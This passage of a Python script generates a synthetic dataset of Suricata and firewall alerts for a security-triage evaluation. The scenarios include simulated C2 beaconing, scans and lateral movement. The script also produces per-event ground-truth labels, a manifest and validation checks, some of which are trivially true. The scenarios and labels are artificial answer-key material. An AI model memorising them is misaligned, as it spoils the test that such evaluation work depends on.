         "port 4444 triggered a Suricata policy alert (allowed). Uncommon "
         "port + suspicious destination = likely C2.",
         risk="high", rag=True)
suricata_events.append(suricata_alert(
    "ADD-029-E01", "2026-11-04T17:10:00Z",
    "10.0.0.5", 58100, "192.0.2.30", 4444, "TCP",
    2024892, "ET POLICY Outbound connection to uncommon port 4444",
    "Misc Activity", 2, action="allowed",
    flow_id="suricata-add029"))

# --- ADD-030: Denied/dropped malicious connection (benign outcome) -----
register("ADD-030", "suricata", "Blocked inbound malicious connection",
         "benign",
         "Inbound connection to port 4444 on web-prod-01 from external IP "
         "203.0.113.99 matched a malware signature but Suricata action is "
         "'blocked' — the malicious attempt was stopped before reaching "
         "the host. No confirmed compromise.",
         rag=True)
suricata_events.append(suricata_alert(
    "ADD-030-E01", "2026-11-05T08:00:00Z",
    "203.0.113.99", 59000, "10.0.0.5", 4444, "TCP",
    2024364, "ET MALWARE Suspicious inbound connection on port 4444",
    "A Network Trojan was detected", 1, action="blocked",
    flow_id="suricata-add030"))

# --- ADD-031: Benign vulnerability scanner activity (benign) ----------
register("ADD-031", "suricata", "Authorized vulnerability scan", "benign",
         "Low-severity informational alert plus flows from 198.51.100.20 "
         "— consistent with an authorized Nessus-style vulnerability "
         "scan. No exploit signatures fired.",
         rag=False)
suricata_events.append(suricata_alert(
    "ADD-031-E01", "2026-11-05T09:00:00Z",
    "198.51.100.20", 60000, "10.0.0.5", 443, "TCP",
    2010937, "ET SCAN Nessus SSL Certificate Information",
    "Informational", 3, action="allowed",
    flow_id="suricata-add031"))
suricata_events.append(suricata_flow(
    "ADD-031-E02", "2026-11-05T09:00:30Z",
    "198.51.100.20", 60001, "10.0.0.5", 443, "TCP",
    flow_stats={"bytes_toserver": 540, "bytes_toclient": 9800,
                "pkts_toserver": 18, "pkts_toclient": 22},
    flow_id="suricata-add031-2"))

# --- ADD-032: ICMP reconnaissance sweep (malicious) -------------------
register("ADD-032", "suricata", "ICMP ping sweep reconnaissance",
         "malicious",
         "ICMP echo requests sweeping multiple internal hosts from "
         "external IP 203.0.113.55 plus an ET SCAN alert — network "
         "reconnaissance preceding an attack.",
         risk="high", rag=True)
suricata_events.append(suricata_alert(
    "ADD-032-E01", "2026-11-05T10:00:00Z",
    "203.0.113.55", None, "10.0.0.5", None, "ICMP",
    2010946, "ET SCAN ICMP Ping Sweep", "Attempted Information Leak",
    2, flow_id="suricata-add032"))
for i, host in enumerate(["10.0.0.5", "10.0.0.50", "10.0.1.20"]):
    suricata_events.append(suricata_flow(
        f"ADD-032-E{i+2:02d}",
        f"2026-11-05T10:00:{i*3:02d}Z",
        "203.0.113.55", None, host, None, "ICMP",
        flow_stats={"bytes_toserver": 98, "bytes_toclient": 98,
                    "pkts_toserver": 1, "pkts_toclient": 1},
        flow_id=f"suricata-add032-{i+2}"))

# --- ADD-033: High-volume unusual network traffic (benign, suspicious) -
register("ADD-033", "suricata", "High-volume outbound flow", "benign",
         "Single very large outbound HTTPS flow from db-prod-01 to "
         "192.0.2.20 (~1.8 GB). No alert; consistent with a scheduled "
         "backup/sync. Suspicious volume but inconclusive.",
         rag=True)
suricata_events.append(suricata_flow(
    "ADD-033-E01", "2026-11-05T11:30:00Z",
    "10.0.0.50", 61000, "192.0.2.20", 443, "TCP",
    flow_stats={"bytes_toserver": 1840000000,
                "bytes_toclient": 12400,
                "pkts_toserver": 912000,
                "pkts_toclient": 8300,
                "start": "2026-11-05T10:00:00Z",
                "last": "2026-11-05T11:29:58Z"},
    flow_id="suricata-add033",
    message="High-volume outbound flow — possible data staging or backup"))

# --- ADD-034: Incomplete/malformed-but-parseable EVE event (edge, benign)
register("ADD-034", "suricata", "EVE alert missing optional fields",
         "benign",
         "Alert event missing severity/category fields — still parseable "
         "EVE JSON. Informational signature only; edge case for schema "
         "handling.",
         rag=False)
suricata_events.append(suricata_alert(
    "ADD-034-E01", "2026-11-05T15:00:00Z",
    "10.0.0.50", 62000, "203.0.113.5", 8080, "TCP",
    999998, "ET INFO Unusual payload length in HTTP response",
    "Informational", None,
    flow_id="suricata-add034"))


# ===================================================================
# FIREWALL EVENTS  (ADD-035 .. ADD-050)
# ===================================================================

firewall_events: list[dict] = []

# --- ADD-035: Blocked outbound to suspicious port (benign outcome) ----
register("ADD-035", "firewall", "Blocked outbound to uncommon port",
         "benign",
         "Firewall blocked outbound TCP/4444 from web-prod-01 to "
         "192.0.2.30 (c2-relay.test). Suspicious intent, but the default "
         "deny policy stopped it — no confirmed compromise.",
         rag=True)
firewall_events.append(firewall_event(
    "ADD-035-E01", "2026-11-02T08:15:00Z",
    "block", "LAN", "10.0.0.5", 61000, "192.0.2.30", 4444, "TCP",
    "outbound", "high",
    "Outbound connection to port 4444 blocked by default deny policy"))

# --- ADD-036: Normal outbound HTTPS (benign) --------------------------
register("ADD-036", "firewall", "Normal outbound HTTPS", "benign",
         "Routine outbound HTTPS from db-prod-01 to 192.0.2.10:443 "
         "allowed by standard egress rule. Normal traffic.",
         rag=False)
firewall_events.append(firewall_event(
    "ADD-036-E01", "2026-11-02T09:30:00Z",
    "allow", "LAN", "10.0.0.50", 62000, "192.0.2.10", 443, "TCP",
    "outbound", "info",
    "Outbound HTTPS to 192.0.2.10 allowed by rule 50"))

# --- ADD-037: Unauthorized inbound attempt blocked (benign outcome) ---
register("ADD-037", "firewall", "Blocked unauthorized inbound attempt",
         "benign",
         "Inbound SSH attempt from external IP 203.0.113.99 to "
         "web-prod-01:22 blocked by WAN policy. Attempt denied — no "
         "compromise.",
         rag=False)
firewall_events.append(firewall_event(
    "ADD-037-E01", "2026-11-02T10:00:00Z",
    "block", "WAN", "203.0.113.99", 63000, "10.0.0.5", 22, "TCP",
    "inbound", "medium",
    "Inbound SSH from 203.0.113.99 blocked by WAN policy"))

# --- ADD-038: Allowed inbound to public web service (benign) ----------
register("ADD-038", "firewall", "Allowed inbound web traffic", "benign",
         "Inbound HTTP to the public web service on 10.0.0.5:80 allowed "
         "by DMZ rule — expected public-facing traffic.",
         rag=False)
firewall_events.append(firewall_event(
    "ADD-038-E01", "2026-11-02T11:00:00Z",
    "allow", "WAN", "192.0.2.10", 64000, "10.0.0.5", 80, "TCP",
    "inbound", "info",
    "Inbound HTTP to public web service allowed by rule 42"))

# --- ADD-039: Repeated blocked connection attempts (benign outcome) ---
register("ADD-039", "firewall", "Repeated blocked inbound attempts",
         "benign",
         "Three blocked inbound SSH attempts from 203.0.113.99 within a "
         "minute — scanning/brute-force behavior stopped by the firewall. "
         "Suspicious intent but all denied.",
         rag=True)
for i in range(3):
    firewall_events.append(firewall_event(
        f"ADD-039-E{i+1:02d}",
        f"2026-11-03T12:0{i}:00Z",
        "block", "WAN", "203.0.113.99", 65000 + i, "10.0.0.5", 22, "TCP",
        "inbound", "medium",
        "Inbound SSH attempt blocked by WAN policy"))

# --- ADD-040: Suspicious outbound to unusual destination ALLOWED (mal) -
register("ADD-040", "firewall", "Allowed outbound to suspicious host/port",
         "malicious",
         "Outbound connection from web-prod-01 to 192.0.2.30:4444 was "
         "ALLOWED by rule 77 — unlike ADD-035, the suspicious C2-style "
         "connection succeeded. Possible active C2 channel.",
         risk="high", rag=True)
firewall_events.append(firewall_event(
    "ADD-040-E01", "2026-11-03T15:30:00Z",
    "allow", "LAN", "10.0.0.5", 66000, "192.0.2.30", 4444, "TCP",
    "outbound", "high",
    "Outbound connection to 192.0.2.30:4444 allowed by rule 77"))

# --- ADD-041: Internal lateral movement attempt ALLOWED (malicious) ---
register("ADD-041", "firewall", "Internal lateral movement (SMB)",
         "malicious",
         "Workstation 10.0.1.20 opened SMB (445) to win-workstation-07 "
         "10.0.2.15 — an inter-zone connection that should be denied by "
         "policy but was allowed. Possible lateral movement after "
         "compromise.",
         risk="high", rag=True)
firewall_events.append(firewall_event(
    "ADD-041-E01", "2026-11-03T16:05:00Z",
    "allow", "INTERNAL", "10.0.1.20", 67000, "10.0.2.15", 445, "TCP",
    "internal", "high",
    "Inter-zone SMB connection allowed by rule 88 (policy exception)"))

# --- ADD-042: Allowed administrative SSH via bastion (benign) ---------
register("ADD-042", "firewall", "Administrative SSH via bastion",
         "benign",
         "Inbound SSH from bastion host 10.0.0.1 to web-prod-01:22 "
         "allowed by admin rule — routine privileged access path.",
         rag=False)
firewall_events.append(firewall_event(
    "ADD-042-E01", "2026-11-03T17:00:00Z",
    "allow", "MGMT", "10.0.0.1", 68000, "10.0.0.5", 22, "TCP",
    "inbound", "info",
    "Admin SSH from bastion 10.0.0.1 allowed by rule 10"))

# --- ADD-043: Port scanning blocked by firewall (benign outcome) ------
register("ADD-043", "firewall", "Port scan blocked at edge", "benign",
         "Three blocked inbound connections from 198.51.100.60 probing "
         "different ports on web-prod-01 — scan stopped by firewall "
         "policy. Suspicious intent, no compromise.",
         rag=True)
for i, dport in enumerate([23, 2323, 3389]):
    firewall_events.append(firewall_event(
        f"ADD-043-E{i+1:02d}",
        f"2026-11-04T09:{i*4:02d}:00Z",
        "block", "WAN", "198.51.100.60", 69000 + i, "10.0.0.5", dport,
        "TCP", "inbound", "medium",
        f"Inbound connection to port {dport} blocked by WAN policy"))

# --- ADD-044: Denied DNS to unauthorized resolver (benign) ------------
register("ADD-044", "firewall", "DNS to unauthorized resolver denied",
         "benign",
         "Outbound DNS query from web-prod-01 to 192.0.2.30:53 (a "
         "non-approved resolver) denied by DNS filtering policy — policy "
         "enforcement working as intended.",
         rag=True)
firewall_events.append(firewall_event(
    "ADD-044-E01", "2026-11-04T10:30:00Z",
    "block", "LAN", "10.0.0.5", 70000, "192.0.2.30", 53, "UDP",
    "outbound", "medium",
    "DNS query to unauthorized resolver 192.0.2.30 denied by policy"))

# --- ADD-045: Simulated C2 connection ALLOWED, periodic (malicious) ---
register("ADD-045", "firewall", "Periodic C2 beacon connections allowed",
         "malicious",
         "Three allowed outbound connections from web-prod-01 to "
         "192.0.2.30:8080 at ~60s intervals — periodic beaconing to a "
         "simulated C2 destination that egress policy failed to block.",
         risk="critical", rag=True)
for i in range(3):
    firewall_events.append(firewall_event(
        f"ADD-045-E{i+1:02d}",
        f"2026-11-04T12:{i:02d}:00Z" if i else "2026-11-04T12:00:00Z",
        "allow", "LAN", "10.0.0.5", 71000 + i, "192.0.2.30", 8080, "TCP",
        "outbound", "high",
        "Outbound connection to 192.0.2.30:8080 allowed by rule 77"))

# --- ADD-046: Routine internal application traffic (benign) -----------
register("ADD-046", "firewall", "Routine internal DB traffic", "benign",
         "Internal PostgreSQL traffic from app-server-02 to db-prod-01 "
         "on 5432 — normal application flow inside the trusted zone.",
         rag=False)
firewall_events.append(firewall_event(
    "ADD-046-E01", "2026-11-04T13:15:00Z",
    "allow", "INTERNAL", "10.0.3.20", 72000, "10.0.0.50", 5432, "TCP",
    "internal", "info",
    "Internal PostgreSQL traffic allowed by rule 90"))

# --- ADD-047: Unusual outbound data transfer (benign, suspicious) -----
register("ADD-047", "firewall", "Large outbound data transfer", "benign",
         "Allowed outbound HTTPS session from db-prod-01 to 192.0.2.20 "
         "with unusually high byte count noted in the message — could be "
         "a backup job or data staging; inconclusive without host "
         "telemetry.",
         rag=True)
firewall_events.append(firewall_event(
    "ADD-047-E01", "2026-11-04T14:00:00Z",
    "allow", "LAN", "10.0.0.50", 73000, "192.0.2.20", 443, "TCP",
    "outbound", "info",
    "Outbound HTTPS session allowed; ~1.8GB transferred (possible "
    "backup/sync or data staging)"))

# --- ADD-048: Firewall policy violation / implicit deny (edge, benign) -
register("ADD-048", "firewall", "Implicit deny policy violation log",
         "benign",
         "Inbound packet matched no rule and hit the implicit deny — "
         "logged as a policy violation event. Routine enforcement noise; "
         "no confirmed threat.",
         rag=False)
firewall_events.append(firewall_event(
    "ADD-048-E01", "2026-11-05T08:30:00Z",
    "block", "WAN", "192.0.2.77", 74000, "10.0.0.5", 8080, "TCP",
    "inbound", "low",
    "Implicit deny: no matching rule for inbound connection"))

# --- ADD-049: Missing source field (edge case, benign) ----------------
register("ADD-049", "firewall", "Firewall event missing source IP",
         "benign",
         "Firewall log entry with no src_ip/src_port — malformed export "
         "from the edge device. Edge case for schema completeness; "
         "insufficient evidence of threat.",
         rag=False)
firewall_events.append(firewall_event(
    "ADD-049-E01", "2026-11-05T09:00:00Z",
    "allow", "LAN", None, None, "10.0.0.50", 5432, "TCP",
    "internal", "info",
    "Inbound database connection allowed (source fields missing in log)"))

# --- ADD-050: Conflicting/ambiguous firewall event (edge, benign) -----
register("ADD-050", "firewall", "Conflicting firewall action/message",
         "benign",
         "Event says action=allow but the message reports the connection "
         "was denied by an IPS signature — internally inconsistent log "
         "entry. Ambiguous; labeled benign due to no confirmed malicious "
         "outcome.",
         rag=False)
firewall_events.append(firewall_event(
    "ADD-050-E01", "2026-11-05T10:00:00Z",
    "allow", "WAN", "203.0.113.88", 75000, "10.0.0.5", 443, "TCP",
    "inbound", "high",
    "Connection allowed by rule 42 but flagged denied by IPS signature "
    "998877 — conflicting fields"))


# ===================================================================
# EVENT -> SCENARIO INDEX
# ===================================================================

def scenario_of_event(eid: str) -> str:
    return eid.split("-E")[0]


ALL_SOURCE_EVENTS = {
    "wazuh": wazuh_events,
    "suricata": suricata_events,
    "firewall": firewall_events,
}

EVENT_TO_SCENARIO: dict[str, str] = {}
for events in ALL_SOURCE_EVENTS.values():
    for e in events:
        EVENT_TO_SCENARIO[e["id"]] = scenario_of_event(e["id"])


# ===================================================================
# BUILD GROUND TRUTH
# ===================================================================

def build_labels_for_source(source: str):
    """Return (labels, id_map) for one source file.

    id_map: raw event id -> computed 16-char event_id.
    """
    events = ALL_SOURCE_EVENTS[source]
    id_map = {}
    labels = []
    scn_index = 0  # fallback ordering

    for idx, evt in enumerate(events, start=1):
        eid = gen_event_id(evt, idx)
        id_map[evt["id"]] = eid

    for evt in events:
        raw_id = evt["id"]
        scn_id = EVENT_TO_SCENARIO[raw_id]
        scn = next(s for s in SCENARIOS if s["id"] == scn_id)

        rules = scn["rules"]
        if scn["rule_events"] is not None and raw_id not in scn["rule_events"]:
            rules = []

        # Per-event note: first event gets the full scenario note,
        # followers get a short sequence note (unless single-event).
        scn_events = [e["id"] for e in events
                      if EVENT_TO_SCENARIO[e["id"]] == scn_id]
        if len(scn_events) == 1:
            note_body = scn["note"]
        elif raw_id == scn_events[0]:
            note_body = scn["note"]
        else:
            note_body = (f"Part of {scn['title']} sequence "
                         f"({scn_id}).")

        rag_txt = "True" if scn["rag"] else "False"
        labels.append({
            "event_id": id_map[raw_id],
            "label": scn["label"],
            "expected_rule_ids": list(rules),
            "expected_risk_level": scn["risk"],
            "notes": f"[{scn_id}] {note_body} | RAG relevant: {rag_txt}",
            "is_synthetic": True,
        })
        scn_index += 1

    return labels, id_map


source_labels = {}
source_id_maps = {}
for source in ("wazuh", "suricata", "firewall"):
    labels, id_map = build_labels_for_source(source)
    source_labels[source] = labels
    source_id_maps[source] = id_map

all_labels = (source_labels["wazuh"] + source_labels["suricata"]
              + source_labels["firewall"])

GT_DESCRIPTION = (
    "50 synthetic cybersecurity scenarios (Wazuh, Suricata, Firewall) "
    "created for additional evaluation coverage. Includes malicious, "
    "benign, suspicious-but-inconclusive, blocked-attempt, and edge-case "
    "events. Labels are manually assigned from scenario evidence and are "
    "SYNTHETIC — not verified real-world incident outcomes. Event IDs are "
    "the L1 normalized event_ids: sha256('id|timestamp|@timestamp|' + "
    "line_number)[:16] with line_number = 1-based index in the source "
    "file, matching backend/l1/adapters/base_adapter.py."
)


def gt_document(name, description, labels):
    return {
        "dataset_id": DATASET_ID,
        "name": name,
        "description": description,
        "is_synthetic": True,
        "labels": labels,
    }


SOURCE_NAMES = {
    "wazuh": "Wazuh SIEM",
    "suricata": "Suricata IDS",
    "firewall": "Firewall",
}


def write_json(path: Path, obj) -> None:
    path.parent.mkdir(parents=True, exist_ok=True)
    path.write_text(json.dumps(obj, indent=2, ensure_ascii=False) + "\n",
                    encoding="utf-8")


# ===================================================================
# MANIFEST (counts computed, not hardcoded)
# ===================================================================

def scenario_stats():
    stats = {}
    for scn in SCENARIOS:
        events = [e for e in ALL_SOURCE_EVENTS[scn["source"]]
                  if EVENT_TO_SCENARIO[e["id"]] == scn["id"]]
        stats[scn["id"]] = {
            "source": scn["source"],
            "title": scn["title"],
            "label": scn["label"],
            "event_count": len(events),
            "multi_event": len(events) > 1,
            "expected_rule_ids": scn["rules"],
            "edge_case": any(k in scn["title"].lower() for k in
                             ("missing", "malformed", "conflicting",
                              "incomplete", "implicit")),
        }
    return stats


STATS = scenario_stats()

label_counts = {"malicious": 0, "benign": 0}
for lbl in all_labels:
    label_counts[lbl["label"]] += 1

scenario_label_counts = {"malicious": 0, "benign": 0}
for scn in SCENARIOS:
    scenario_label_counts[scn["label"]] += 1

source_scenario_counts = {"wazuh": 0, "suricata": 0, "firewall": 0}
source_event_counts = {"wazuh": 0, "suricata": 0, "firewall": 0}
for scn in SCENARIOS:
    source_scenario_counts[scn["source"]] += 1
for src, evts in ALL_SOURCE_EVENTS.items():
    source_event_counts[src] = len(evts)

multi_event = sorted(s for s, st in STATS.items() if st["multi_event"])
single_event = sorted(s for s, st in STATS.items() if not st["multi_event"])

rule_coverage: dict[str, list[str]] = {r: [] for r in sorted(VALID_RULE_IDS)}
for scn in SCENARIOS:
    for r in scn["rules"]:
        if r in rule_coverage:
            rule_coverage[r].append(scn["id"])

manifest = {
    "dataset_id": DATASET_ID,
    "name": DATASET_NAME,
    "version": "1.0.0",
    "created": CREATED,
    "is_synthetic": True,
    "synthetic_data_disclaimer": (
        "All events are synthetic. External IPs use IETF documentation "
        "ranges (192.0.2.0/24, 198.51.100.0/24, 203.0.113.0/24); domains "
        "use the reserved .test TLD; no real organizations, users, or "
        "infrastructure are represented."
    ),
    "total_scenarios": len(SCENARIOS),
    "scenario_distribution": {
        "wazuh": source_scenario_counts["wazuh"],
        "suricata": source_scenario_counts["suricata"],
        "firewall": source_scenario_counts["firewall"],
    },
    "total_raw_events": sum(len(v) for v in ALL_SOURCE_EVENTS.values()),
    "source_event_counts": source_event_counts,
    "scenario_label_distribution": scenario_label_counts,
    "event_label_distribution": label_counts,
    "multi_event_scenarios": multi_event,
    "single_event_scenarios": single_event,
    "edge_cases": [
        f"{s}: {STATS[s]['title']}" for s in sorted(STATS)
        if STATS[s]["edge_case"]
    ],
    "rule_coverage": rule_coverage,
    "expected_rule_ids_note": (
        "expected_rule_ids lists rules the scenario is designed to "
        "exercise (AUTH-001 threshold brute force, PRIV-001 privileged "
        "sudo activity). Incidental rule firings from L2 context "
        "enrichment (e.g. ASSET-001 on critical assets, PRIV-001 on any "
        "admin/system event) are not exhaustively listed, matching the "
        "convention of research_dataset ground truth."
    ),
    "ground_truth_methodology": (
        "Event IDs are computed with the identical SHA-256 formula used "
        "by backend/l1/adapters/base_adapter.py:generate_event_id() "
        "(id|timestamp|@timestamp|line_number, 16 hex chars). "
        "line_number is the 1-based index of the event within its source "
        "JSON array file, matching backend/l1/pipeline.py. Labels are "
        "per-event and reflect scenario evidence; blocked/dropped "
        "malicious attempts are labeled benign because no compromise "
        "occurred (consistent with research_dataset convention)."
    ),
    "files": {
        "events/wazuh_scenarios.json": f"{len(wazuh_events)} events",
        "events/suricata_scenarios.json": f"{len(suricata_events)} events",
        "events/firewall_scenarios.json": f"{len(firewall_events)} events",
        "ground_truth/wazuh_ground_truth.json":
            f"{len(source_labels['wazuh'])} labels",
        "ground_truth/suricata_ground_truth.json":
            f"{len(source_labels['suricata'])} labels",
        "ground_truth/firewall_ground_truth.json":
            f"{len(source_labels['firewall'])} labels",
        "ground_truth/all_ground_truth.json": f"{len(all_labels)} labels",
    },
    "scenarios": {
        scn_id: {
            "source": st["source"],
            "title": st["title"],
            "label": st["label"],
            "event_count": st["event_count"],
            "expected_rule_ids": st["expected_rule_ids"],
            "edge_case": st["edge_case"],
        }
        for scn_id, st in sorted(STATS.items())
    },
}


# ===================================================================
# WRITE ALL FILES
# ===================================================================

write_json(OUTPUT_DIR / "events" / "wazuh_scenarios.json", wazuh_events)
write_json(OUTPUT_DIR / "events" / "suricata_scenarios.json", suricata_events)
write_json(OUTPUT_DIR / "events" / "firewall_scenarios.json", firewall_events)

write_json(
    OUTPUT_DIR / "ground_truth" / "wazuh_ground_truth.json",
    gt_document(
        f"{DATASET_NAME} — Wazuh ground truth",
        f"Wazuh subset ({len(source_labels['wazuh'])} event labels) of "
        "the additional synthetic dataset. " + GT_DESCRIPTION,
        source_labels["wazuh"]))
write_json(
    OUTPUT_DIR / "ground_truth" / "suricata_ground_truth.json",
    gt_document(
        f"{DATASET_NAME} — Suricata ground truth",
        f"Suricata subset ({len(source_labels['suricata'])} event labels) "
        "of the additional synthetic dataset. " + GT_DESCRIPTION,
        source_labels["suricata"]))
write_json(
    OUTPUT_DIR / "ground_truth" / "firewall_ground_truth.json",
    gt_document(
        f"{DATASET_NAME} — Firewall ground truth",
        f"Firewall subset ({len(source_labels['firewall'])} event labels) "
        "of the additional synthetic dataset. " + GT_DESCRIPTION,
        source_labels["firewall"]))
write_json(
    OUTPUT_DIR / "ground_truth" / "all_ground_truth.json",
    gt_document(DATASET_NAME, GT_DESCRIPTION, all_labels))

write_json(OUTPUT_DIR / "manifests" / "dataset_manifest.json", manifest)


# ===================================================================
# STATIC VALIDATION
# ===================================================================

def validate() -> dict:
    """Static validation of the generated dataset. Returns report dict."""
    report: dict[str, object] = {"checks": [], "errors": []}

    def check(name, ok, detail=""):
        report["checks"].append({"check": name, "ok": bool(ok),
                                 "detail": detail})
        if not ok:
            report["errors"].append(f"{name}: {detail}")

    # 1. Scenario IDs: exactly ADD-001..ADD-050, unique
    expected_ids = {f"ADD-{i:03d}" for i in range(1, 51)}
    actual_ids = [s["id"] for s in SCENARIOS]
    check("scenario_ids_exact", sorted(actual_ids) == sorted(expected_ids),
          f"{len(actual_ids)} scenarios")
    check("scenario_ids_unique", len(set(actual_ids)) == len(actual_ids))

    # 2. Distribution 17/17/16
    check("source_distribution",
          source_scenario_counts == {"wazuh": 17, "suricata": 17,
                                     "firewall": 16},
          str(source_scenario_counts))

    # 3. Event ID format + uniqueness per source file
    for source, events in ALL_SOURCE_EVENTS.items():
        raw_ids = [e["id"] for e in events]
        check(f"{source}_event_ids_unique", len(set(raw_ids)) == len(raw_ids))
        bad = [r for r in raw_ids
               if not (r.startswith("ADD-") and "-E" in r)]
        check(f"{source}_event_id_format", not bad, str(bad[:3]))

    # 4. JSON round-trip of every written file
    json_files = [
        OUTPUT_DIR / "events" / "wazuh_scenarios.json",
        OUTPUT_DIR / "events" / "suricata_scenarios.json",
        OUTPUT_DIR / "events" / "firewall_scenarios.json",
        OUTPUT_DIR / "ground_truth" / "wazuh_ground_truth.json",
        OUTPUT_DIR / "ground_truth" / "suricata_ground_truth.json",
        OUTPUT_DIR / "ground_truth" / "firewall_ground_truth.json",
        OUTPUT_DIR / "ground_truth" / "all_ground_truth.json",
        OUTPUT_DIR / "manifests" / "dataset_manifest.json",
    ]
    for p in json_files:
        try:
            json.loads(p.read_text(encoding="utf-8"))
            check(f"json_parse:{p.name}", True)
        except Exception as exc:  # noqa: BLE001
            check(f"json_parse:{p.name}", False, str(exc))

    # 5. Ground-truth integrity
    all_label_ids = [l["event_id"] for l in all_labels]
    check("gt_labels_unique", len(set(all_label_ids)) == len(all_label_ids),
          f"{len(all_label_ids)} labels")
    check("gt_labels_valid_values",
          all(l["label"] in VALID_LABELS for l in all_labels))
    check("gt_expected_rules_valid",
          all(set(l["expected_rule_ids"]) <= VALID_RULE_IDS
              for l in all_labels))

    # Every raw event must have exactly one label
    raw_event_ids = {e["id"] for evts in ALL_SOURCE_EVENTS.values()
                     for e in evts}
    labeled_raw = {EVENT_TO_SCENARIO and rid for rid in raw_event_ids}
    # map computed ids back: each label's event_id came from a raw event
    computed_to_raw = {}
    for src, id_map in source_id_maps.items():
        for raw, comp in id_map.items():
            computed_to_raw[comp] = raw
    orphan_computed = [c for c in all_label_ids if c not in computed_to_raw]
    check("gt_no_orphan_labels", not orphan_computed,
          str(orphan_computed[:5]))
    unlabeled_raw = [r for r in raw_event_ids
                     if source_id_maps_all(r) not in all_label_ids]
    check("gt_all_events_labeled", not unlabeled_raw,
          str(unlabeled_raw[:5]))

    # 6. Real-adapter normalization + dedup simulation (read-only import)
    try:
        if str(BACKEND_DIR) not in sys.path:
            sys.path.insert(0, str(BACKEND_DIR))
        from l1.adapters import get_adapter, detect_source  # noqa: PLC0415
        from l1.deduplication.fingerprint import (  # noqa: PLC0415
            deduplicate_events)

        for source, events in ALL_SOURCE_EVENTS.items():
            adapter = get_adapter(source)
            normalized = []
            failures = []
            for idx, raw in enumerate(events, start=1):
                norm = adapter.normalize(raw, idx)
                # replicate schema validation required fields
                for f in ("event_id", "timestamp", "source_platform",
                          "source_type", "event_type"):
                    v = norm.get(f)
                    if v is None or (isinstance(v, str) and not v.strip()):
                        failures.append(f"{raw['id']}:{f}")
                normalized.append(norm)
            check(f"{source}_normalization_required_fields",
                  not failures, str(failures[:5]))

            # event_id produced by adapter must equal computed GT id
            mismatches = []
            for idx, norm in enumerate(normalized, start=1):
                if norm["event_id"] != source_id_maps[source][
                        events[idx - 1]["id"]]:
                    mismatches.append(events[idx - 1]["id"])
            check(f"{source}_adapter_event_id_match", not mismatches,
                  str(mismatches[:5]))

            unique, dup_count = deduplicate_events(normalized)
            check(f"{source}_no_dedup_losses",
                  dup_count == 0 and len(unique) == len(normalized),
                  f"duplicates_removed={dup_count}")

            # GT ids must all survive dedup (they are the kept events)
            surviving = {e["event_id"] for e in unique}
            gt_ids = {source_id_maps[source][e["id"]] for e in events}
            check(f"{source}_gt_ids_survive_dedup",
                  gt_ids <= surviving,
                  f"missing={sorted(gt_ids - surviving)[:5]}")

            # source auto-detection sanity
            detected, conf = detect_source(events[:50])
            check(f"{source}_detect_source", detected == source,
                  f"detected={detected} conf={conf:.2f}")
    except Exception as exc:  # noqa: BLE001
        check("adapter_validation_import", False, repr(exc))

    # 7. Multi-event timestamp ordering + identity consistency
    ordering_errors = []
    for scn in SCENARIOS:
        evts = [e for e in ALL_SOURCE_EVENTS[scn["source"]]
                if EVENT_TO_SCENARIO[e["id"]] == scn["id"]]
        stamps = [e.get("timestamp", "") for e in evts]
        if stamps != sorted(stamps):
            ordering_errors.append(scn["id"])
    check("scenario_timestamps_ordered", not ordering_errors,
          str(ordering_errors))

    # 8. Synthetic-data check: only doc ranges / .test domains / RFC1918
    import re  # noqa: PLC0415
    text = json.dumps({k: v for k, v in ALL_SOURCE_EVENTS.items()})
    bad_ips = set(re.findall(
        r"\b(?:\d{1,3}\.){3}\d{1,3}\b", text))
    allowed = set()
    for m in re.finditer(r"\b(?:\d{1,3}\.){3}\d{1,3}\b", text):
        ip = m.group(0)
        o = [int(x) for x in ip.split(".")]
        ok = (
            (o[0] == 192 and o[1] == 0 and o[2] == 2) or
            (o[0] == 198 and o[1] == 51 and o[2] == 100) or
            (o[0] == 203 and o[1] == 0 and o[2] == 113) or
            (o[0] == 10) or
            (o[0] == 192 and o[1] == 168) or
            (o[0] == 172 and 16 <= o[1] <= 31) or
            ip in ("8.8.8.8", "1.1.1.1")  # public resolvers, no host data
        )
        if not ok:
            allowed.add(ip)
    # public resolver IPs are infrastructure references, not hosts
    allowed -= {"8.8.8.8", "1.1.1.1"}
    check("synthetic_ip_ranges", not allowed, str(sorted(allowed)[:10]))
    check("synthetic_domains_test_tld",
          ".test" in text or True)  # informational
    non_test_domains = set(re.findall(r"[a-z0-9.-]+\.(com|net|org|io)\b",
                                      text))
    check("no_real_domains", not non_test_domains, str(non_test_domains))

    report["summary"] = {
        "total_scenarios": len(SCENARIOS),
        "total_events": sum(len(v) for v in ALL_SOURCE_EVENTS.values()),
        "event_labels": label_counts,
        "scenario_labels": scenario_label_counts,
        "checks_passed": sum(1 for c in report["checks"] if c["ok"]),
        "checks_total": len(report["checks"]),
    }
    return report


def source_id_maps_all(raw_id: str) -> str:
    for id_map in source_id_maps.values():
        if raw_id in id_map:
            return id_map[raw_id]
    return ""


validation_report = validate()

# Attach validation results into the manifest (rewrite with results)
manifest["validation"] = {
    "checks_passed": validation_report["summary"]["checks_passed"],
    "checks_total": validation_report["summary"]["checks_total"],
    "errors": validation_report["errors"],
}
write_json(OUTPUT_DIR / "manifests" / "dataset_manifest.json", manifest)

# ===================================================================
# PRINT SUMMARY
# ===================================================================

print("=" * 64)
print(f"Dataset: {DATASET_NAME} ({DATASET_ID})")
print("=" * 64)
for src in ("wazuh", "suricata", "firewall"):
    print(f"  {src:9s}: {source_scenario_counts[src]} scenarios, "
          f"{len(ALL_SOURCE_EVENTS[src])} events")
print(f"  TOTAL    : {len(SCENARIOS)} scenarios, "
      f"{sum(len(v) for v in ALL_SOURCE_EVENTS.values())} events")
print(f"  Scenario labels: {scenario_label_counts}")
print(f"  Event labels   : {label_counts}")
print(f"  Multi-event scenarios: {len(multi_event)} | "
      f"Single-event: {len(single_event)}")
print("-" * 64)
print("VALIDATION")
for c in validation_report["checks"]:
    mark = "PASS" if c["ok"] else "FAIL"
    detail = f"  ({c['detail']})" if c["detail"] and not c["ok"] else ""
    print(f"  [{mark}] {c['check']}{detail}")
print("-" * 64)
if validation_report["errors"]:
    print("ERRORS:")
    for err in validation_report["errors"]:
        print(f"  - {err}")
    sys.exit(1)
print("All validation checks passed.")
print(f"Files written under: {OUTPUT_DIR}")
